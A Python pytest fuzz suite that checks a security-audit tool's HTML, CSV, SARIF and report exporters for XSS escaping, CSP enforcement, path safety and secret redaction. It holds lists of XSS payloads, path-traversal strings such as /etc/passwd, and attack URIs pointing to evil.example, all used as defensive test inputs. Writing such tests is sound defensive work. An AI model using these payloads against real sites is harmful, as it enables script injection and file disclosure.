"""Deterministic XSS, injection, CSP, redaction, and invariant fuzz suite for Wave 11 exporters.

Covers all Wave 11 exporter hardening invariants, including regression assertions
for all 12 fixes from Wave 11b (board #1294).
"""

from __future__ import annotations

import csv
import html
import io
import json
import random
import re
import sys
import types
import zipfile
from html.parser import HTMLParser
from typing import Any
from unittest.mock import patch

import pytest
from jinja2 import Template

from app.services.deliverable_bundle import (
    _neutralize_csv_cell,
    build_deliverable_zip,
    build_findings_csv,
)
from app.services.executive_slide_generator import generate_executive_slides
from app.services.html_report.diff_and_charts import (
    _render_attack_path_svg,
    _render_call_chain_dag,
    _render_evidence_chain_dag,
    _render_redos_sparkline_svg,
)
from app.services.html_report_generator import (
    HTML_REPORT_CSP,
    generate_interactive_html_report,
    highlight_diff_pygments,
    render_horizontal_bars_svg,
    render_score_gauge_svg,
    render_severity_domain_svg,
    render_shadowlens_emblem_svg,
    render_side_by_side_diff,
    safe_json_for_script,
)
from app.services.ide_diagnostics_exporter import (
    LSP_SCHEMA,
    VSCODE_MATCHER_SCHEMA,
    _safe_rel_path,
    export_ide_diagnostics,
)
from app.services.pr_audit_renderer import (
    build_pr_annotations,
    evaluate_pr_gate,
    render_pr_markdown,
)
from app.services.report_generator import ReportGenerator
from app.services.report_generator_pkg.issue_processing import escape_html, process_issues
from app.services.report_generator_pkg.publication_context import build_agent_publication_context
from app.services.report_generator_pkg.templates_publication import PUBLICATION_REPORT_TEMPLATE
from app.services.sarif_export import _safe_sarif_rel_path, export_task_sarif

SEED = 20270102
EXPECTED_CSP = (
    "default-src 'none'; style-src 'unsafe-inline'; script-src 'unsafe-inline'; "
    "img-src data:; font-src data:;"
)

# Synthetic placeholder tokens formatted to trigger redaction rules without real secrets.
DUMMY_TOKENS: tuple[str, ...] = (
    "ghp_A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8",
    "sk-proj-W11FuzzDummyKey0123456789abcdef",
    "AKIAIOSFODNN7EXAMPLE",
    "AIzaSyDummyKeyForFuzzTesting0123456789ab",
)
DUMMY_URL_PASS = "W11FuzzPass99"
DUMMY_URL_CRED = f"https://fuzzsvc:{DUMMY_URL_PASS}@git.internal.local/org/repo.git"
DUMMY_KV_SECRET = "w11-kv-secret-value-987654"
DUMMY_HDR_SECRET = "w11-hdr-secret-value-543210"
DUMMY_OAST_CANARY = "oast-canary-w11-0123456789abcdef"
ALL_LEAK_NEEDLES: tuple[str, ...] = (
    *DUMMY_TOKENS,
    DUMMY_URL_PASS,
    DUMMY_KV_SECRET,
    DUMMY_HDR_SECRET,
)

XSS_PAYLOADS: tuple[str, ...] = (
    "<script>alert(1)</script>",
    "</script><script>alert(2)</script>",
    "</SCRIPT><ScRiPt>alert(3)</sCrIpT>",
    '"><img src=x onerror=alert(1)>',
    "'/><svg onload=alert(1)>",
    "<svg/onload=alert(1)>",
    "<iframe src='javascript:alert(1)'></iframe>",
    "javascript:alert(document.domain)",
    "JaVaScRiPt:alert(1)",
    "data:text/html,<script>alert(1)</script>",
    "data:image/svg+xml,<svg onload=alert(1)>",
    'x"; } body { background: url(https://evil.example/x); } /*',
    "</style><script>alert(1)</script><style>",
    "expression(alert(1))",
    "`<img src=x onerror=alert(1)>`",
    "a|b|c\n## Injected Heading\n<script>alert(1)</script>",
    "<!-- --><script>alert(1)</script><!--",
    "]]><script>alert(1)</script>",
    "line1\u2028alert(1)\u2029</script>",
)

CONTROL_STRINGS: tuple[str, ...] = (
    "\x00",
    "a\x00b",
    "\x01\x02\x07\x08\x0b\x0c\x1f\x7f",
    "foo\r\nbar",
    "foo\rbar",
    "foo\nbar",
    "tab\there",
    "trail\\",
)

# CSV formula prefixes neutralized by deliverable_bundle._FORMULA_PREFIXES.
ACTIVE_FORMULA_PREFIXES: tuple[str, ...] = ("=", "+", "-", "@", "\t", "\r", "\n")

URI_SCHEME_ATTACKS: tuple[str, ...] = (
    "javascript:alert(1)",
    "JaVaScRiPt:alert(1)",
    "data:text/html,<script>alert(1)</script>",
    "http://evil.example/payload.py",
    "https://evil.example/payload.py",
    "file:///etc/passwd",
    "./javascript:alert(1)",
    "/workspace/https://evil.example/payload.py",
    "src/../data:text/html,<svg onload=alert(1)>",
)

PATH_ATTACKS_ENFORCED: tuple[str, ...] = (
    "/etc/passwd",
    "///etc/shadow",
    "/a/../../etc/passwd",
    "/workspace//etc/passwd",
    "/workspace/../etc/passwd",
    "/workspace/a/../../etc/passwd",
    "/workspace/C:/Windows/System32",
    "C:\\Windows\\System32\\cmd.exe",
    "a/../../etc/passwd",
    "../secret.env",
    "..",
    "\\etc\\passwd",
    "src/a\x00b.py",
    "src/a\nb.py",
    "src/a\x7fb.py",
    *URI_SCHEME_ATTACKS,
)


class _StrictHtmlAuditor(HTMLParser):
    """Collect tags, attributes, event handlers, external URLs, and script contents."""

    def __init__(self) -> None:
        super().__init__(convert_charrefs=False)
        self.script_count = 0
        self.scripts: list[str] = []
        self.event_handlers: list[tuple[str, str]] = []
        self.active_external_urls: list[tuple[str, str, str]] = []
        self.dangerous_href_srcs: list[tuple[str, str, str]] = []
        self.meta_csp: list[str] = []
        self.styles: list[str] = []
        self._in_script = False
        self._in_style = False
        self._buf: list[str] = []
        self._script_depth = 0
        self.unbalanced_script = False

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        low_tag = tag.lower()
        attr_map = {k.lower(): v for k, v in attrs}

        for k, v in attrs:
            lk = k.lower()
            val = v or ""
            if lk.startswith("on"):
                self.event_handlers.append((low_tag, lk))
            if lk in {"src", "href", "action", "formaction", "xlink:href"}:
                stripped = val.strip().lower()
                if stripped.startswith(("javascript:", "vbscript:", "data:text/html")):
                    self.dangerous_href_srcs.append((low_tag, lk, val))
                if low_tag in {"script", "link", "img", "iframe", "object", "embed"} and stripped:
                    if not stripped.startswith(
                        ("data:image/png;base64,", "data:image/jpeg;base64,")
                    ):
                        self.active_external_urls.append((low_tag, lk, val))
                elif low_tag == "a" and stripped.startswith(("http://", "https://", "//")):
                    self.active_external_urls.append((low_tag, lk, val))

        if (
            low_tag == "meta"
            and (attr_map.get("http-equiv") or "").lower() == "content-security-policy"
        ):
            self.meta_csp.append(attr_map.get("content") or "")

        if low_tag == "script":
            self.script_count += 1
            self._script_depth += 1
            self._in_script = True
            self._buf = []
        elif low_tag == "style":
            self._in_style = True
            self._buf = []

    def handle_endtag(self, tag: str) -> None:
        low_tag = tag.lower()
        if low_tag == "script":
            if self._script_depth <= 0:
                self.unbalanced_script = True
            else:
                self._script_depth -= 1
            if self._in_script:
                self.scripts.append("".join(self._buf))
                self._in_script = False
                self._buf = []
        elif low_tag == "style" and self._in_style:
            self.styles.append("".join(self._buf))
            self._in_style = False
            self._buf = []

    def handle_data(self, data: str) -> None:
        if self._in_script or self._in_style:
            self._buf.append(data)


def _audit_html(doc: str) -> _StrictHtmlAuditor:
    auditor = _StrictHtmlAuditor()
    auditor.feed(doc)
    auditor.close()
    return auditor


def _assert_no_leaked_tokens(text: str, context: str) -> None:
    for needle in ALL_LEAK_NEEDLES:
        assert needle not in text, f"Leaked dummy secret {needle!r} in {context}"


def _assert_strict_json(obj: Any) -> str:
    dumped = json.dumps(obj, ensure_ascii=False, allow_nan=False)
    reparsed = json.loads(
        dumped,
        parse_constant=lambda c: (_ for _ in ()).throw(ValueError(f"Non-JSON constant: {c}")),
    )
    assert isinstance(reparsed, type(obj))
    return dumped


def _check_css_string_and_brace_balance(css_text: str) -> None:
    """Verify CSS quotes close cleanly (no unescaped trailing backslash) and braces balance."""
    depth = 0
    in_quote: str | None = None
    in_comment = False
    i = 0
    n = len(css_text)
    while i < n:
        ch = css_text[i]
        nxt = css_text[i + 1] if i + 1 < n else ""
        if in_comment:
            if ch == "*" and nxt == "/":
                in_comment = False
                i += 2
                continue
            i += 1
            continue
        if in_quote is not None:
            if ch == "\\":
                if nxt == in_quote:
                    raise AssertionError(
                        f"CSS backslash escapes closing {in_quote!r} near: {css_text[max(0, i - 30) : i + 30]!r}"
                    )
                i += 2
                continue
            if ch == in_quote:
                in_quote = None
            elif ch in ("\n", "\r"):
                raise AssertionError(
                    f"Unclosed CSS string across newline near: {css_text[max(0, i - 30) : i + 30]!r}"
                )
            i += 1
            continue
        if ch == "/" and nxt == "*":
            in_comment = True
            i += 2
            continue
        if ch in ('"', "'"):
            in_quote = ch
        elif ch == "{":
            depth += 1
        elif ch == "}":
            depth -= 1
            assert depth >= 0, (
                f"Unbalanced CSS closing brace near: {css_text[max(0, i - 30) : i + 30]!r}"
            )
        i += 1
    assert in_quote is None, f"Unclosed CSS quote {in_quote!r}"
    assert not in_comment, "Unclosed CSS comment"
    assert depth == 0, f"Unbalanced CSS brace depth={depth}"


def _strip_fenced_code_blocks(md: str) -> tuple[str, list[str]]:
    """Strip GFM backtick fences and assert all fences are properly closed."""
    outside: list[str] = []
    fences: list[str] = []
    open_len = 0
    for line in md.splitlines():
        m = re.match(r"^(`{3,})(.*)$", line)
        if open_len == 0:
            if m:
                open_len = len(m.group(1))
                fences.append(line)
            else:
                outside.append(line)
        else:
            if m and len(m.group(1)) >= open_len and not m.group(2).strip():
                open_len = 0
            else:
                fences.append(line)
    assert open_len == 0, "Unclosed fenced code block in rendered Markdown"
    return "\n".join(outside), fences


def _rand_token(rng: random.Random) -> str:
    return rng.choice(DUMMY_TOKENS)


def _rand_finding(
    rng: random.Random,
    idx: int,
    *,
    allow_secret_in_unredacted_pdf_fields: bool = True,
    safe_rule_slug: bool = False,
    safe_pr_markdown_fields: bool = False,
    finite_proof_floats: bool = False,
) -> dict[str, Any]:
    tok = _rand_token(rng)
    p1 = rng.choice(XSS_PAYLOADS)
    p2 = rng.choice(XSS_PAYLOADS)
    ctrl = rng.choice(CONTROL_STRINGS)
    sev = rng.choice(("critical", "high", "medium", "low", "info"))
    dom = rng.choice(("security", "quality", "performance"))
    cwe = rng.choice(("CWE-79", "CWE-89", "CWE-918", "CWE-78", "CWE-22", None))
    raw_path = rng.choice((f"src/mod_{idx}.py", *PATH_ATTACKS_ENFORCED))
    diff = (
        f"--- a/src/mod_{idx}.py\n"
        f"+++ b/src/mod_{idx}.py\n"
        f"@@ -1,2 +1,2 @@\n"
        f"-render('{p1}')  # {tok}\n"
        f"+render(escape('{p2}'))  # safe\n"
    )
    meta_tok = tok if allow_secret_in_unredacted_pdf_fields else ""
    md_title = (
        f"Finding {idx} | col | {tok}"
        if safe_pr_markdown_fields
        else f"Title {idx} {p1} {ctrl} {tok}"
    )
    md_note = f"note {tok}" if safe_pr_markdown_fields else f"note {p1} {tok}"
    md_patch_status = (
        rng.choice(("patch_verified", "patch_failed", "patch_apply_error"))
        if safe_pr_markdown_fields
        else rng.choice(("patch_verified", "patch_failed", f"patch_err{p1}", "patch_apply_error"))
    )
    md_proto = "http" if safe_pr_markdown_fields else rng.choice(("http", "dns", f"http{p1}"))
    rule_id = (
        f"rule-{idx}"
        if safe_rule_slug
        else rng.choice((f"rule-{p1}", f"shadowlens/a]b\n{p1}", f"CWE-{idx}"))
    )
    growth_ratio = (
        12.3
        if finite_proof_floats
        else rng.choice((12.3, 0.5, float("nan"), float("inf"), float("-inf")))
    )

    finding: dict[str, Any] = {
        "id": f"f-{idx}-{ctrl}-{p1[:12]}",
        "finding_id": f"f-{idx}",
        "title": md_title.strip(),
        "message": f"Msg {p2} {tok}".strip(),
        "severity": sev,
        "issue_domain": dom,
        "vulnerability_type": rng.choice(("xss", "sql_injection", "ssrf", "code_injection")),
        "issue_type": f"issue_{idx}",
        "category": f"cat_{idx}",
        "rule_id": rule_id,
        "cwe_id": cwe,
        "file_path": raw_path,
        "line_start": rng.choice((1, 5, 42, -1, 0, None)),
        "line_end": rng.choice((5, 10, 50, None)),
        "line_number": rng.choice((1, 7, None)),
        "column_start": rng.choice((1, 3, 0, None)),
        "column_end": rng.choice((2, 12, None)),
        "description": f"Desc {p1} {p2} {DUMMY_URL_CRED}",
        "code_snippet": f"x = '{p1}'; password = '{DUMMY_KV_SECRET}'",
        "suggestion": f"Fix {p2} {tok}",
        "fix_description": f"Apply patch {p1} {tok}",
        "fix_diff": diff,
        "fix_code": diff,
        "poc_code": (
            f"curl -H 'Authorization: Bearer {tok}' 'http://example.invalid/?q={p1}'\n\n"
            f"GET /?q={p2} HTTP/1.1\nHost: example.invalid\nCookie: sid={DUMMY_HDR_SECRET}\n"
        ),
        "critic_verdict": rng.choice(("accepted", "inconclusive", f"v-{p1}-{meta_tok}")),
        "critic_reasoning": f"Reason {p1} {tok}",
        "attack_preconditions": [f"pre {p1} {tok}"],
        "ai_explanation": f"explain {p2} {tok}",
        "counter_evidence": [f"ce {p1} {tok}", {"location": f"loc-{idx}", "reason": f"{p2} {tok}"}],
        "verification_tier": rng.choice(
            ("tier_a_live_verified", "tier_a_poc", "unverified", f"tier-{p1}-{tok}")
        ),
        "evidence_chain": [
            {
                "step": 1,
                "role": f"source-{p1}",
                "file_path": f"src/ev_{idx}.py",
                "line_start": 3,
                "symbol": f"fn-{p1}-{meta_tok}",
                "access_path": f"req.{p2}",
                "dispatch_kind": "virtual_dispatch",
                "explanation": f"exp {p1} {tok}",
                "code_snippet": f"src = '{p2}' # {tok}",
            },
            {
                "step": 2,
                "role": "sink",
                "file_path": f"src/sink_{idx}.py",
                "line_start": 11,
                "symbol": f"sink-{p2}",
                "explanation": f"sink {tok}",
            },
        ],
        "finding_metadata": {
            "issue_domain": dom,
            "patch_verification": {
                "patch_status": md_patch_status,
                "applied_diff": diff,
                "summary_excerpt": md_note,
            },
            "external_verification": {
                "source": rng.choice(("nornelle", f"ext-{p1}")),
                "verifypack_id": f"VP-{idx}-{p1[:8]}",
                "summary": f"vp {p2} {tok}",
            },
            "sanitizer_proof": {
                "verdict": rng.choice(("bypassable", "sound", "inconclusive")),
                "reasoning": f"san {p1} {tok}",
                "surviving_payloads": [{"payload": p1, "technique": p2, "reason": f"why {tok}"}],
            },
        },
        "verification_artifact": {
            "verification_mode": "browser_live_proof",
            "browser_live_proof": {
                "confirmed": rng.choice((True, False)),
                "mode": "dom_xss" if safe_pr_markdown_fields else f"dom_xss {p1}",
                "evidence_summary": f"blp {p2} {tok}",
            },
            "oast_proof": {
                "verified": True,
                "token": DUMMY_OAST_CANARY if idx % 2 == 0 else tok,
                "protocols_observed": [md_proto],
                "events": [
                    {
                        "protocol": "http",
                        "timestamp": "2027-01-02T00:00:00Z",
                        "peer": "10.0.0.1",
                        "detail": f"/?q={p1}&k={tok}",
                    }
                ],
                "hit_count": 1,
                "elapsed_ms": 12.5,
            },
            "symbolic_proof": {
                "status": "sat_bypass_proven",
                "solver": f"z3-{p1[:6]}",
                "witness_input": f"{p1}{tok}",
                "unsat_core": [f"c-{p2}"],
            },
            "native_crash_proof": {
                "verified": True,
                "sanitizer": f"asan {p1[:6]}",
                "error_type": "heap-overflow"
                if safe_pr_markdown_fields
                else f"heap-overflow {p2[:8]}",
                "crash_frames": [f"#0 {p1} {tok}"],
                "witness_input": p2,
            },
            "redos_proof": {
                "verified": True,
                "timing_curve": {
                    "lengths": [10, 20, 30],
                    "timings_ms": [1.2, 8.4, 99.1],
                    "timed_out_at": 30,
                    "growth_ratio": growth_ratio,
                    "catastrophic": True,
                },
            },
            "fuzz_proof": {
                "verified": True,
                "engine": f"libfuzzer-{p1[:6]}",
                "sanitizer": "asan",
                "error_type": "crash",
                "crash_input_preview": f"{p1}{tok}",
                "minimized_len": 8,
                "executions": 100,
                "coverage_edges": 42,
            },
            "topology_proof": {
                "verified": True,
                "scenario": f"mesh-{p1[:6]}",
                "services_started": ["api", f"db-{p2[:6]}"],
                "network_isolated": True,
                "evidence": {
                    "password": DUMMY_KV_SECRET,
                    "api_key": DUMMY_HDR_SECRET,
                    "secret": DUMMY_TOKENS[1],
                    "cookie": f"session={DUMMY_KV_SECRET}",
                    "authorization": f"Custom {DUMMY_HDR_SECRET}",
                    "headers": [
                        ["X-Api-Key", DUMMY_HDR_SECRET],
                        {"name": "Authorization", "value": DUMMY_KV_SECRET},
                    ],
                    "note": f"ok {p1}",
                },
                "observations": [f"obs {p2} {tok}"],
            },
        },
    }
    if dom != "security":
        finding["domain_metrics"] = {f"m-{p1[:6]}": f"v-{p2[:6]}-{tok}"}
    return finding


# ---------------------------------------------------------------------------
# 1. html_report/
# ---------------------------------------------------------------------------


class TestHtmlReportXssAndRedactionFuzz:
    def test_interactive_html_report_fuzz_csp_structure_and_redaction(self) -> None:
        rng = random.Random(SEED)
        assert HTML_REPORT_CSP == EXPECTED_CSP

        for round_idx in range(12):
            locale = rng.choice(("en-US", "zh-CN"))
            audit_domain = rng.choice(("security", "quality", "performance", "all"))
            findings = [_rand_finding(rng, i) for i in range(rng.randint(0, 6))]
            suppressed = [
                {
                    "title": f"Sup {rng.choice(XSS_PAYLOADS)} {_rand_token(rng)}",
                    "severity": rng.choice(("high", "low")),
                    "file_path": rng.choice(PATH_ATTACKS_ENFORCED),
                    "suppression_rule": {
                        "status": f"accepted_risk {rng.choice(XSS_PAYLOADS)}",
                        "reason": f"why {rng.choice(XSS_PAYLOADS)} {_rand_token(rng)}",
                        "expires_at": f"2028-01-01 {rng.choice(XSS_PAYLOADS)}",
                    },
                }
            ]
            task = {
                "id": f"t-{round_idx}-{rng.choice(CONTROL_STRINGS)}-{_rand_token(rng)}",
                "project_name": f"Proj {rng.choice(XSS_PAYLOADS)} {_rand_token(rng)}",
                "engine_version": f"v2 {rng.choice(XSS_PAYLOADS)}",
                "engine_mode": f"deep {rng.choice(CONTROL_STRINGS)}",
                "audit_profile": rng.choice(XSS_PAYLOADS),
                "status": "completed",
                "branch_name": f"main/{rng.choice(XSS_PAYLOADS)}/{_rand_token(rng)}",
                "security_score": rng.choice((0.0, 42.5, 99.9, None, float("nan"), float("inf"))),
                "generated_at": "2027-01-02T00:00:00+00:00",
                "repo_stats": {
                    "call_chains": [
                        {
                            "entrypoint_label": f"GET /?x={rng.choice(XSS_PAYLOADS)}&t={_rand_token(rng)}",
                            "entrypoint_file": rng.choice(PATH_ATTACKS_ENFORCED),
                            "sink_label": f"eval {rng.choice(XSS_PAYLOADS)}",
                            "sink_file": "app/sink.py",
                            "sink_line": 9,
                            "access_path": f"req.{rng.choice(XSS_PAYLOADS)}",
                            "hops": [
                                {
                                    "edge_kind": f"direct {rng.choice(XSS_PAYLOADS)}",
                                    "symbol": f"s-{rng.choice(XSS_PAYLOADS)}",
                                    "file_path": rng.choice(PATH_ATTACKS_ENFORCED),
                                    "line": 3,
                                    "dispatch_kind": "virtual_dispatch",
                                }
                            ],
                        }
                    ],
                    "quality_hotspots": {
                        "hotspots": {f"src/{rng.choice(XSS_PAYLOADS)}.py": 72.5},
                        "metrics_summary": {
                            f"metric-{round_idx}-{_rand_token(rng)}": (
                                f"{rng.choice(XSS_PAYLOADS)} {_rand_token(rng)}"
                            )
                        },
                    },
                    "reachable_sca": {
                        "summary": {
                            "total_dependencies": 10,
                            "total_vulnerabilities": 2,
                            "reachable_confirmed": 1,
                            "imported_only": 1,
                            "unreachable_dependency": 0,
                        },
                        "top_reachable_cves": [
                            {
                                "cve_id": f"CVE-2026-0001 {rng.choice(XSS_PAYLOADS)}",
                                "package": f"pkg-{rng.choice(XSS_PAYLOADS)}",
                                "installed_version": "1.0.0",
                                "severity": "critical",
                                "reachability": f"reachable {rng.choice(XSS_PAYLOADS)}",
                                "fixed_version": f"2.0.0 {_rand_token(rng)}",
                            }
                        ],
                    },
                },
            }

            doc = generate_interactive_html_report(
                task,
                findings,
                locale=locale,
                audit_domain=audit_domain,
                suppressed_findings=suppressed,
            )

            auditor = _audit_html(doc)
            assert auditor.meta_csp == [EXPECTED_CSP]
            assert auditor.script_count == 2
            assert not auditor.unbalanced_script
            assert auditor.event_handlers == []
            assert auditor.active_external_urls == []
            assert auditor.dangerous_href_srcs == []

            # Embedded JSON script must parse cleanly as strict RFC 8259 JSON with no raw HTML delimiters.
            raw_json = auditor.scripts[0]
            assert "<" not in raw_json and ">" not in raw_json and "&" not in raw_json
            assert "\u2028" not in raw_json and "\u2029" not in raw_json
            parsed = json.loads(
                raw_json,
                parse_constant=lambda c: (_ for _ in ()).throw(ValueError(f"bad JSON {c}")),
            )
            assert len(parsed["findings"]) == len(findings)

            for forbidden in (
                "innerHTML",
                "outerHTML",
                "insertAdjacentHTML",
                "document.write",
                "eval(",
            ):
                assert forbidden not in auditor.scripts[1]

            _assert_no_leaked_tokens(doc, f"html_report round={round_idx} domain={audit_domain}")
            for css_block in auditor.styles:
                _check_css_string_and_brace_balance(css_block)

    def test_html_helpers_escape_svg_diff_and_json_edge_cases(self) -> None:
        rng = random.Random(SEED + 1)
        for p in (*XSS_PAYLOADS, *CONTROL_STRINGS):
            encoded = safe_json_for_script({"payload": p, "tok": _rand_token(rng)})
            assert (
                "</" not in encoded
                and "<" not in encoded
                and ">" not in encoded
                and "&" not in encoded
            )
            assert "\u2028" not in encoded and "\u2029" not in encoded
            assert json.loads(encoded)["payload"] == p

            emblem = render_shadowlens_emblem_svg(32, color=p)
            gauge = render_score_gauge_svg(
                rng.choice((50.0, None, float("nan"), float("inf"))), label=p
            )
            bars = render_horizontal_bars_svg([(p, 50.0)], bar_color=p, aria_label=p)
            matrix_svg = render_severity_domain_svg({"security": {"critical": 1}}, locale=p)
            diff_hl = highlight_diff_pygments(
                f"--- a/x\n+++ b/x\n@@ -1 +1 @@\n-{p}\n+{p} {DUMMY_TOKENS[0]}\n"
            )
            diff_sbs = render_side_by_side_diff(
                f"--- a/x\n+++ b/x\n@@ -1 +1 @@\n-{p}\n+{p} {DUMMY_TOKENS[0]}\n"
            )
            dag = _render_attack_path_svg([{"kind": p, "label": p, "loc": p}], svg_id=p, title=p)
            cc = _render_call_chain_dag({"entrypoint_label": p, "sink_label": p, "hops": []}, 0)
            ev = _render_evidence_chain_dag(
                [{"role": p, "symbol": p, "file_path": p, "line": p}], 0
            )
            spark = _render_redos_sparkline_svg(
                {"lengths": [p, 2], "timings_ms": [1.0, float("nan")], "timed_out_at": p}
            )

            for name, fragment in (
                ("emblem", emblem),
                ("gauge", gauge),
                ("bars", bars),
                ("matrix", matrix_svg),
                ("diff_hl", diff_hl),
                ("diff_sbs", diff_sbs),
                ("dag", dag),
                ("cc", cc),
                ("ev", ev),
                ("spark", spark),
            ):
                aud = _audit_html(fragment)
                assert aud.event_handlers == [], f"{name} emitted event handler for {p!r}"
                assert aud.dangerous_href_srcs == [], f"{name} emitted dangerous href/src for {p!r}"
                assert aud.script_count == 0, f"{name} emitted <script> for {p!r}"
                _assert_no_leaked_tokens(fragment, f"html helper {name}")

        # Regression #1, #2: executive slides CSP meta tag + hotspot_metrics key redaction
        slide_html = generate_executive_slides(
            {"id": "t1", "project_name": "SlidesProj"},
            [],
            repo_stats={
                "quality_hotspots": {
                    "hotspots": {"a.py": 80.0},
                    "metrics_summary": {f"metric-{DUMMY_TOKENS[0]}": "ok"},
                }
            },
            audit_domain="quality",
            locale="en",
        )
        slide_aud = _audit_html(slide_html)
        assert slide_aud.meta_csp == [EXPECTED_CSP]
        _assert_no_leaked_tokens(slide_html, "executive_slides hotspot_metrics key")

        # Regression #2, #3: HTML report hotspot_metrics key & timed_out_at non-int secret
        html_doc = generate_interactive_html_report(
            {"id": "t2"},
            [
                {
                    "id": "f-redos",
                    "title": "ReDoS",
                    "severity": "high",
                    "verification_artifact": {
                        "redos_proof": {
                            "verified": True,
                            "timing_curve": {
                                "lengths": [10],
                                "timings_ms": [1.0],
                                "timed_out_at": DUMMY_TOKENS[0],
                            },
                        }
                    },
                }
            ],
            repo_stats={
                "quality_hotspots": {
                    "hotspots": {"a.py": 80.0},
                    "metrics_summary": {f"metric-{DUMMY_TOKENS[1]}": "ok"},
                }
            },
            audit_domain="quality",
            locale="en",
        )
        _assert_no_leaked_tokens(html_doc, "html_report hotspot_metrics key and timed_out_at")

        # Regression #4: safe_json_for_script sanitizes NaN/Inf/-Inf recursively
        nan_json = safe_json_for_script(
            {
                "ratio": float("nan"),
                "nested": [float("inf"), float("-inf"), {"v": 1.5}],
                "tup": (float("nan"), 2),
            }
        )
        assert json.loads(
            nan_json,
            parse_constant=lambda c: (_ for _ in ()).throw(ValueError(f"bad JSON {c}")),
        ) == {"ratio": None, "nested": [None, None, {"v": 1.5}], "tup": [None, 2]}


# ---------------------------------------------------------------------------
# 2. report_generator_pkg/
# ---------------------------------------------------------------------------


class TestReportGeneratorPkgXssCssAndRedactionFuzz:
    def test_escape_html_and_process_issues_fuzz(self) -> None:
        rng = random.Random(SEED + 2)
        for p in (*XSS_PAYLOADS, *CONTROL_STRINGS):
            escaped = escape_html(p)
            assert escaped is not None
            assert str(escaped) == html.escape(p, quote=True)

        issues = [_rand_finding(rng, i) for i in range(25)]
        processed = process_issues(issues)
        assert len(processed) == len(issues)
        for item in processed:
            for key in (
                "title",
                "description",
                "suggestion",
                "code_snippet",
                "file_path",
                "critic_verdict",
                "critic_reasoning",
                "fix_code",
                "status",
            ):
                val = item.get(key)
                if val is not None:
                    _assert_no_leaked_tokens(str(val), f"process_issues.{key}")
            for ce in item.get("counter_evidence_list") or ():
                _assert_no_leaked_tokens(str(ce), "process_issues.counter_evidence")
            for step in item.get("evidence_chain") or ():
                for sk in (
                    "step",
                    "role",
                    "file_path",
                    "line_start",
                    "symbol",
                    "explanation",
                    "code_snippet",
                ):
                    sv = step.get(sk)
                    if sv is not None:
                        _assert_no_leaked_tokens(str(sv), f"process_issues.evidence_chain.{sk}")

        # Regression #11: explicit token redaction in file_path, critic_verdict, and evidence_chain fields
        tok = DUMMY_TOKENS[0]
        red_item = process_issues(
            [
                {
                    "title": "t",
                    "severity": "high",
                    "file_path": f"src/{tok}.py",
                    "critic_verdict": f"accepted-{tok}",
                    "evidence_chain": [
                        {
                            "step": f"1-{tok}",
                            "role": f"source-{tok}",
                            "file_path": f"ev/{tok}.py",
                            "line_start": f"10-{tok}",
                            "symbol": f"fn-{tok}",
                        }
                    ],
                }
            ]
        )[0]
        for field in ("file_path", "critic_verdict"):
            _assert_no_leaked_tokens(str(red_item[field]), f"regression process_issues.{field}")
        for field in ("step", "role", "file_path", "line_start", "symbol"):
            _assert_no_leaked_tokens(
                str(red_item["evidence_chain"][0][field]),
                f"regression evidence_chain.{field}",
            )

    def test_publication_template_fuzz_xss_css_breakout_and_redaction(self) -> None:
        rng = random.Random(SEED + 3)
        tpl = Template(PUBLICATION_REPORT_TEMPLATE, autoescape=True)

        for round_idx in range(10):
            locale = rng.choice(("zh", "en"))
            domain = rng.choice(("security", "quality", "performance", "all"))
            task = {
                "id": rng.choice(
                    (
                        "1234567\\",
                        f"{_rand_token(rng)}-suffix",
                        f"task{round_idx:04d}-suffix-{rng.choice(XSS_PAYLOADS)[:12]}",
                    )
                ),
                "project_name": (
                    f"Proj {rng.choice(XSS_PAYLOADS)} {rng.choice(CONTROL_STRINGS)} "
                    f"{_rand_token(rng)}"
                ),
                "branch_name": f"br-{rng.choice(XSS_PAYLOADS)}-{_rand_token(rng)}",
                "commit_sha": f"abc-{_rand_token(rng)}",
                "engine_version": f"v2-{rng.choice(XSS_PAYLOADS)}",
                "engine_mode": "deep",
                "security_score": rng.choice((75.0, None, float("nan"))),
                "generated_at": "2027-01-02T00:00:00+00:00",
                "analyzed_files": 4,
            }
            findings = [_rand_finding(rng, i) for i in range(rng.randint(1, 5))]
            ctx = build_agent_publication_context(
                task,
                findings,
                project=task["project_name"],
                locale=locale,
                audit_domain=domain,
                suppressed_findings=[
                    {
                        "title": f"Sup {rng.choice(XSS_PAYLOADS)}",
                        "severity": "low",
                        "file_path": "sup/item.py",
                        "suppression_rule": {
                            "status": "wont_fix",
                            "reason": rng.choice(XSS_PAYLOADS),
                        },
                    }
                ],
            )
            rendered = tpl.render(**ctx)
            auditor = _audit_html(rendered)
            assert auditor.script_count == 0
            assert auditor.event_handlers == []
            assert auditor.active_external_urls == []
            assert auditor.dangerous_href_srcs == []
            for css_block in auditor.styles:
                _check_css_string_and_brace_balance(css_block)
            _assert_no_leaked_tokens(rendered, f"publication template round={round_idx}")

        # Regression #12: trailing backslash in task["id"] & pre-slice token redaction
        bs_ctx = build_agent_publication_context(
            {"id": "1234567\\", "project_name": "P"},
            [],
            locale="en",
        )
        assert bs_ctx["report_id"] == "AGENT-1234567\\\\"
        bs_rendered = tpl.render(**bs_ctx)
        for css_block in _audit_html(bs_rendered).styles:
            _check_css_string_and_brace_balance(css_block)

        tok_ctx = build_agent_publication_context(
            {"id": DUMMY_TOKENS[0], "project_name": "P"},
            [],
            locale="en",
        )
        assert DUMMY_TOKENS[0][:8] not in tok_ctx["report_id"]
        _assert_no_leaked_tokens(tpl.render(**tok_ctx), "publication_context task.id token")

    def test_standard_task_and_instant_reports_escape_and_restrict_url_fetcher(self) -> None:
        captured: list[dict[str, Any]] = []

        class _FakeWeasyHtml:
            def __init__(self, *, string: str, url_fetcher: Any) -> None:
                captured.append({"string": string, "url_fetcher": url_fetcher})

            def write_pdf(self, buf: io.BytesIO, **_kwargs: Any) -> None:
                buf.write(b"%PDF-1.4\n%fake\n")

        class _FakeFontConfig:
            pass

        fake_weasy = types.ModuleType("weasyprint")
        fake_weasy.HTML = _FakeWeasyHtml  # type: ignore[attr-defined]
        fake_text = types.ModuleType("weasyprint.text")
        fake_fonts = types.ModuleType("weasyprint.text.fonts")
        fake_fonts.FontConfiguration = _FakeFontConfig  # type: ignore[attr-defined]
        fake_urls = types.ModuleType("weasyprint.urls")

        class _FakeUrlResp:
            def __init__(self, url: str, body: bytes, headers: dict[str, str]) -> None:
                self.url = url
                self.body = body
                self.headers = headers

        fake_urls.URLFetcherResponse = _FakeUrlResp  # type: ignore[attr-defined]

        rng = random.Random(SEED + 4)
